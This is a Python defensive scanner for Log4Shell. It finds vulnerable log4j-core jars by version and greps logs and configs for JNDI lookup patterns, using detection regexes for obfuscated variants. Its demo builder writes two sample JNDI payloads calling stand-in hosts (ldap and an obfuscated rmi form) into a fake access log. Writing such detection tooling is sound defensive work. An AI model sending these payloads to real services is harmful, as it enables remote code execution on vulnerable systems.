#!/usr/bin/env python3
"""
log4shell-scanner
=================

A defensive scanner for the Log4Shell family of vulnerabilities:

  * CVE-2021-44228  (Log4Shell, JNDI RCE)   -- log4j-core 2.0-beta9 .. 2.14.1
  * CVE-2021-45046  (incomplete fix / DoS)  -- affects up to 2.15.0
  * CVE-2021-45105  (DoS)                    -- affects up to 2.16.0

What it does:
  1. Walks a directory tree and finds .jar / .war archives.
  2. Detects the log4j-core version -- first from the filename, then
     authoritatively by reading pom.properties / MANIFEST.MF inside the archive
     with the standard-library ``zipfile`` module.
  3. Flags versions vulnerable to the CVEs above.
  4. Greps source / config / log files for exploit patterns such as
     ``${jndi:ldap://`` (both live payloads and obfuscated variants).
  5. Reports affected files and remediation (upgrade to 2.17.1+).

DEFENSIVE USE ONLY. Run it against systems and artefacts you are authorised to
assess. It does not exploit anything -- it only reads and pattern-matches.

Pure Python standard library (uses ``zipfile``). No third-party dependencies.
"""

import argparse
import os
import re
import sys
import zipfile

# --------------------------------------------------------------------------- #
# Version handling
# --------------------------------------------------------------------------- #
# Fully patched baseline. Anything below this is reported.
SAFE_VERSION = (2, 17, 1)

# Filename form: log4j-core-2.14.1.jar
_FNAME_VER = re.compile(r"log4j-core-([0-9]+\.[0-9]+(?:\.[0-9]+)?)", re.I)
# pom.properties: version=2.14.1
_POM_VER = re.compile(r"^version=([0-9]+\.[0-9]+(?:\.[0-9]+)?)", re.I | re.M)
# MANIFEST.MF: Implementation-Version: 2.14.1
_MF_VER = re.compile(r"Implementation-Version:\s*([0-9]+\.[0-9]+(?:\.[0-9]+)?)", re.I)


def parse_version(text):
    parts = text.strip().split(".")
    nums = []
    for p in parts[:3]:
        m = re.match(r"(\d+)", p)
        nums.append(int(m.group(1)) if m else 0)
    while len(nums) < 3:
        nums.append(0)
    return tuple(nums)


def cve_findings(ver):
    """Return a list of (cve, note) for a parsed version tuple, or []."""
    findings = []
    if ver is None:
        return findings
    # CVE-2021-44228: 2.0-beta9 (~2.0) up to and including 2.14.1
    if (2, 0, 0) <= ver <= (2, 14, 1):
        findings.append(("CVE-2021-44228",
                         "Critical RCE via JNDI lookup (Log4Shell)."))
    # CVE-2021-45046: up to and including 2.15.0
    if (2, 0, 0) <= ver <= (2, 15, 0):
        findings.append(("CVE-2021-45046",
                         "Incomplete fix; RCE/DoS in certain configs."))
    # CVE-2021-45105: up to and including 2.16.0
    if (2, 0, 0) <= ver <= (2, 16, 0):
        findings.append(("CVE-2021-45105",
                         "Uncontrolled recursion -> Denial of Service."))
    return findings


# --------------------------------------------------------------------------- #
# Archive inspection
# --------------------------------------------------------------------------- #
ARCHIVE_EXT = (".jar", ".war", ".ear")


def version_from_archive(path):
    """Inspect a jar/war for the log4j-core version.

    Returns (version_tuple_or_None, source_string).
    Priority: internal pom.properties > MANIFEST.MF > filename.
    """
    # filename hint first (works even if the archive can't be opened)
    fname_ver = None
    m = _FNAME_VER.search(os.path.basename(path))
    if m:
        fname_ver = parse_version(m.group(1))

    try:
        with zipfile.ZipFile(path) as zf:
            names = zf.namelist()
            # 1. pom.properties for log4j-core (most authoritative)
            for n in names:
                low = n.lower()
                if low.endswith("pom.properties") and "log4j-core" in low:
                    try:
                        data = zf.read(n).decode("utf-8", "replace")
                    except KeyError:
                        continue
                    pm = _POM_VER.search(data)
                    # confirm it's really log4j-core
                    if pm and "log4j-core" in data.lower():
                        return parse_version(pm.group(1)), "pom.properties ({})".format(n)
            # 2. Is log4j-core even present? (class marker)
            has_log4j = any("org/apache/logging/log4j/core/" in n for n in names) \
                or any("log4j-core" in n.lower() for n in names)
            # 3. MANIFEST.MF version (only trust if log4j-core is present)
            if has_log4j:
                for n in names:
                    if n.upper().endswith("MANIFEST.MF"):
                        data = zf.read(n).decode("utf-8", "replace")
                        mm = _MF_VER.search(data)
                        if mm and "log4j" in data.lower():
                            return parse_version(mm.group(1)), "MANIFEST.MF ({})".format(n)
                # log4j-core present but no readable version -> fall back to name
                if fname_ver:
                    return fname_ver, "filename (log4j-core present in archive)"
    except (zipfile.BadZipFile, OSError) as exc:
        if fname_ver:
            return fname_ver, "filename (archive unreadable: {})".format(exc)
        return None, "unreadable archive: {}".format(exc)

    # Not identifiable as log4j-core inside; use filename only if it named it
    if fname_ver:
        return fname_ver, "filename only"
    return None, "no log4j-core detected"


# --------------------------------------------------------------------------- #
# Exploit-pattern grep
# --------------------------------------------------------------------------- #
GREP_EXT = (".log", ".txt", ".conf", ".config", ".xml", ".properties",
            ".json", ".yaml", ".yml", ".java", ".py", ".js", ".sh", ".out")

# Live JNDI payloads and common obfuscations.
JNDI_PATTERNS = [
    # straightforward payload: ${jndi:ldap://...}
    re.compile(r"\$\{jndi:(ldap|ldaps|rmi|dns|iiop|nis|corba)://", re.I),
    re.compile(r"\$\{jndi:", re.I),
    # obfuscation via lookups on the same segment: ${lower:j}ndi , ${::-j}ndi ,
    # ${${lower:j}ndi:rmi://...}  -- a nested lookup that reconstructs "...ndi:"
    re.compile(r"\$\{[^}]*(lower|upper|env|sys|date|main|::-)[^}]*\}[a-z]*ndi",
               re.I),
    # a brace splitting j from ndi is a strong obfuscation signal: j}ndi:
    re.compile(r"\}ndi:", re.I),
    re.compile(r"\$\{::-j\}", re.I),
]


def grep_jndi(path, max_bytes=2_000_000):
    hits = []
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            for lineno, line in enumerate(fh, 1):
                for pat in JNDI_PATTERNS:
                    if pat.search(line):
                        hits.append((lineno, line.strip()[:200]))
                        break
                if len(hits) >= 50:
                    break
    except (OSError, UnicodeError):
        pass
    return hits


# --------------------------------------------------------------------------- #
# Scanner
# --------------------------------------------------------------------------- #
class Report:
    def __init__(self):
        self.archives = []      # (path, version, source, findings)
        self.grep_hits = []     # (path, [(lineno, text), ...])
        self.scanned_files = 0
        self.scanned_archives = 0

    @property
    def vulnerable_archives(self):
        return [a for a in self.archives if a[3]]


def scan_tree(root):
    rep = Report()
    for dirpath, _dirs, files in os.walk(root):
        for name in files:
            path = os.path.join(dirpath, name)
            low = name.lower()
            if low.endswith(ARCHIVE_EXT):
                rep.scanned_archives += 1
                ver, source = version_from_archive(path)
                findings = cve_findings(ver)
                rep.archives.append((path, ver, source, findings))
            elif low.endswith(GREP_EXT):
                rep.scanned_files += 1
                hits = grep_jndi(path)
                if hits:
                    rep.grep_hits.append((path, hits))
    return rep


def vstr(ver):
    return ".".join(str(x) for x in ver) if ver else "unknown"


def print_report(rep, root):
    print("=" * 70)
    print("  log4shell-scanner report")
    print("  root: {}".format(os.path.abspath(root)))
    print("=" * 70)
    print("Scanned {} archive(s) and {} text/config/log file(s).".format(
        rep.scanned_archives, rep.scanned_files))
    print()

    print("--- Archives (log4j-core detection) ---")
    if not rep.archives:
        print("  (no .jar/.war/.ear archives found)")
    for path, ver, source, findings in rep.archives:
        status = "VULNERABLE" if findings else "ok"
        print("  [{}] {}".format(status, path))
        print("        version: {}   (via {})".format(vstr(ver), source))
        for cve, note in findings:
            print("        !! {}: {}".format(cve, note))
    print()

    print("--- Exploit-pattern matches (JNDI payloads in text/logs) ---")
    if not rep.grep_hits:
        print("  (no ${jndi:...} patterns found)")
    for path, hits in rep.grep_hits:
        print("  [MATCH] {} ({} hit(s))".format(path, len(hits)))
        for lineno, text in hits[:5]:
            print("        L{}: {}".format(lineno, text))
    print()

    vuln = rep.vulnerable_archives
    print("--- Summary ---")
    print("  Vulnerable archives:      {}".format(len(vuln)))
    print("  Files with JNDI patterns: {}".format(len(rep.grep_hits)))
    print()
    if vuln or rep.grep_hits:
        print("--- Remediation ---")
        print("  * Upgrade log4j-core to 2.17.1 or later (2.12.4 for Java 7,")
        print("    2.3.2 for Java 6) to address CVE-2021-44228 / -45046 / -45105.")
        print("  * Remove the JndiLookup class if you cannot upgrade:")
        print("    zip -q -d log4j-core-*.jar "
              "org/apache/logging/log4j/core/lookup/JndiLookup.class")
        print("  * Block/monitor outbound LDAP/RMI; investigate any ${jndi:...}")
        print("    hits in logs as potential exploitation attempts.")
    else:
        print("  No vulnerable log4j-core archives or JNDI patterns detected.")
    return 1 if (vuln or rep.grep_hits) else 0


# --------------------------------------------------------------------------- #
# Sample-tree builder (used by --demo and buildable standalone)
# --------------------------------------------------------------------------- #
def build_sample_tree(base):
    """Create samples/ with a fake vulnerable jar and a log containing a payload."""
    libs = os.path.join(base, "app", "libs")
    logs = os.path.join(base, "app", "logs")
    os.makedirs(libs, exist_ok=True)
    os.makedirs(logs, exist_ok=True)

    # 1. Fake vulnerable jar: a real zip with a log4j-core pom.properties inside.
    jar_path = os.path.join(libs, "log4j-core-2.14.1.jar")
    pom = ("# Generated sample -- NOT the real Apache artefact\n"
           "version=2.14.1\n"
           "groupId=org.apache.logging.log4j\n"
           "artifactId=log4j-core\n")
    manifest = ("Manifest-Version: 1.0\r\n"
                "Implementation-Title: Apache Log4j Core\r\n"
                "Implementation-Version: 2.14.1\r\n"
                "Implementation-Vendor: The Apache Software Foundation\r\n\r\n")
    with zipfile.ZipFile(jar_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("META-INF/MANIFEST.MF", manifest)
        zf.writestr("META-INF/maven/org.apache.logging.log4j/log4j-core/"
                    "pom.properties", pom)
        # a marker class path so detection sees log4j-core structure
        zf.writestr("org/apache/logging/log4j/core/lookup/JndiLookup.class",
                    b"\xca\xfe\xba\xbe(placeholder bytecode)")

    # 2. A safe/patched jar to show a non-vulnerable result.
    safe_jar = os.path.join(libs, "log4j-core-2.17.1.jar")
    with zipfile.ZipFile(safe_jar, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("META-INF/MANIFEST.MF",
                    manifest.replace("2.14.1", "2.17.1"))
        zf.writestr("META-INF/maven/org.apache.logging.log4j/log4j-core/"
                    "pom.properties", pom.replace("2.14.1", "2.17.1"))
        zf.writestr("org/apache/logging/log4j/core/lookup/JndiLookup.class",
                    b"\xca\xfe\xba\xbe(placeholder bytecode)")

    # 3. An unrelated jar (no log4j) to show clean handling.
    other_jar = os.path.join(libs, "commons-lang3-3.12.0.jar")
    with zipfile.ZipFile(other_jar, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("META-INF/MANIFEST.MF",
                    "Manifest-Version: 1.0\r\nImplementation-Version: 3.12.0\r\n\r\n")
        zf.writestr("org/apache/commons/lang3/StringUtils.class", b"\xca\xfe\xba\xbe")

    # 4. A log file with a JNDI exploitation attempt.
    with open(os.path.join(logs, "access.log"), "w", encoding="utf-8") as fh:
        fh.write("2026-07-18 10:01:22 GET /  200 curl/7.79\n")
        fh.write('2026-07-18 10:02:05 GET / 200 "User-Agent: '
                 '${jndi:ldap://malicious-example.test:1389/a}"\n')
        fh.write('2026-07-18 10:02:44 GET /login 401 "X-Api: '
                 '${${lower:j}ndi:rmi://evil-example.test/b}"\n')
        fh.write("2026-07-18 10:03:10 GET /health 200 kube-probe/1.28\n")

    # 5. A benign config to show non-matches are not flagged.
    with open(os.path.join(base, "app", "config.properties"), "w",
              encoding="utf-8") as fh:
        fh.write("app.name=demo\nlog.level=INFO\n")

    return base


# --------------------------------------------------------------------------- #
# Demo
# --------------------------------------------------------------------------- #
def run_demo():
    here = os.path.dirname(os.path.abspath(__file__))
    samples = os.path.join(here, "samples")
    # Ensure the (binary) sample archives exist; rebuild them deterministically.
    build_sample_tree(samples)
    print("Building/refreshing sample tree at: {}\n".format(samples))
    rep = scan_tree(samples)
    return print_report(rep, samples)


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #
def build_parser():
    p = argparse.ArgumentParser(
        description="Defensive scanner for Log4Shell (CVE-2021-44228 / -45046 / "
                    "-45105). Detects vulnerable log4j-core jars and JNDI "
                    "exploit patterns in logs/config. Defensive use only.")
    p.add_argument("path", nargs="?", help="directory tree to scan")
    p.add_argument("--demo", action="store_true",
                   help="build and scan the bundled sample tree, then exit")
    p.add_argument("--build-samples", action="store_true",
                   help="(re)create the samples/ tree and exit")
    return p


def main(argv=None):
    args = build_parser().parse_args(argv)

    if args.build_samples:
        here = os.path.dirname(os.path.abspath(__file__))
        build_sample_tree(os.path.join(here, "samples"))
        print("Sample tree written to samples/")
        return 0

    if args.demo:
        return run_demo()

    if not args.path:
        build_parser().print_help()
        return 0

    if not os.path.isdir(args.path):
        print("Not a directory: {}".format(args.path))
        return 2

    rep = scan_tree(args.path)
    return print_report(rep, args.path)


if __name__ == "__main__":
    sys.exit(main())
